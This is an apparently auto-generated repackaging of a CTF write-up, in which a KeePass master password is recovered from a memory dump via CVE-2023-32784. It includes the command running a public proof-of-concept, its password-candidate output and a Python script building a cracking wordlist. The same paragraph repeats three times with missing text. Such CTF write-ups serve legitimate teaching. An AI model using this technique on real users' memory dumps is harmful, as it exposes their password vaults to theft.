# keepass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-33AB1893BD56430B`
> Repository: Gh05t-1337/CTF-Writeups
> Original path: DBH2023-Qualifiers/keepass/Readme.md
> Source: https://github.com/Gh05t-1337/CTF-Writeups/blob/4c43d13e2c10e47ae4cdd4ca1d67f3a973209ec3/DBH2023-Qualifiers/keepass/Readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** DBH 2023 Qualifiers
**Difficulty:** 

## Description

A kdbx Database and a KeePass.DMP file were provided. The challenge is, to decrypt the kdbx database.

## Concept

A kdbx Database and a KeePass.DMP file were provided. The challenge is, to decrypt the kdbx database.

## Objective

Reproduce the documented solution for keepass and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

python, file, john

## Phases

### exploitation: Solution

KeePass had a vulnerability, that allowed a hacker to extract the master password for a kdbx database from a dump file, see CVE-2023-32784. I used poc.py from https://github.com/CMEPW/keepass-dump-masterkey to exploit the vulnerability: I then made a "wordlist.txt" out of it, using the following python code: The master key is: Open the kdbx Database using it to get the flag: <REDACTED_FLAG>

```python
python3 poc.py -d KeePass.DMP
```

### exploitation: Solution (command 2)

KeePass had a vulnerability, that allowed a hacker to extract the master password for a kdbx database from a dump file, see CVE-2023-32784. I used poc.py from https://github.com/CMEPW/keepass-dump-masterkey to exploit the vulnerability: I then made a "wordlist.txt" out of it, using the following python code: The master key is: Open the kdbx Database using it to get the flag: <REDACTED_FLAG>

Documented artifact:
2023-09-19 16:25:11,241 [.] [main] Opened KeePass.DMP
Possible password: <REDACTED_SECRET>
Possible password: <REDACTED_SECRET>
Possible password: <REDACTED_SECRET>
Possible password: <REDACTED_SECRET>
Possible password: <REDACTED_SECRET>
Possible password: <REDACTED_SECRET>
Possible password: <REDACTED_SECRET>
Possible password: <REDACTED_SECRET>
Possible password: <REDACTED_SECRET>
Possible password: <REDACTED_SECRET>
Possible password: <REDACTED_SECRET>
Possible password: <REDACTED_SECRET>
Possible password: <REDACTED_SECRET>
Possible password: ●;deutschlands00_00B3ST3R00_00Hack3r2023

### exploitation: Solution (command 3)

KeePass had a vulnerability, that allowed a hacker to extract the master password for a kdbx database from a dump file, see CVE-2023-32784. I used poc.py from https://github.com/CMEPW/keepass-dump-masterkey to exploit the vulnerability: I then made a "wordlist.txt" out of it, using the following python code: The master key is: Open the kdbx Database using it to get the flag: <REDACTED_FLAG>

```python
password=<REDACTED_SECRET>'
second_char=['3','N','c','d','e','f','g','-','#','W','X','C','0',';']
first_char=[chr(i) for i in range(32,128)]

wordlist=[]
for s in second_char:
	for f in first_char:
		wordlist+=[f+s+password]

with open('wordlist.txt','w') as f:
	for word in wordlist:
		f.write(word+'\n')
```

## Source

- Repository: `Gh05t-1337/CTF-Writeups`
- Path: `DBH2023-Qualifiers/keepass/Readme.md`
- Commit: `4c43d13e2c10e47ae4cdd4ca1d67f3a973209ec3`
- URL: https://github.com/Gh05t-1337/CTF-Writeups/blob/4c43d13e2c10e47ae4cdd4ca1d67f3a973209ec3/DBH2023-Qualifiers/keepass/Readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
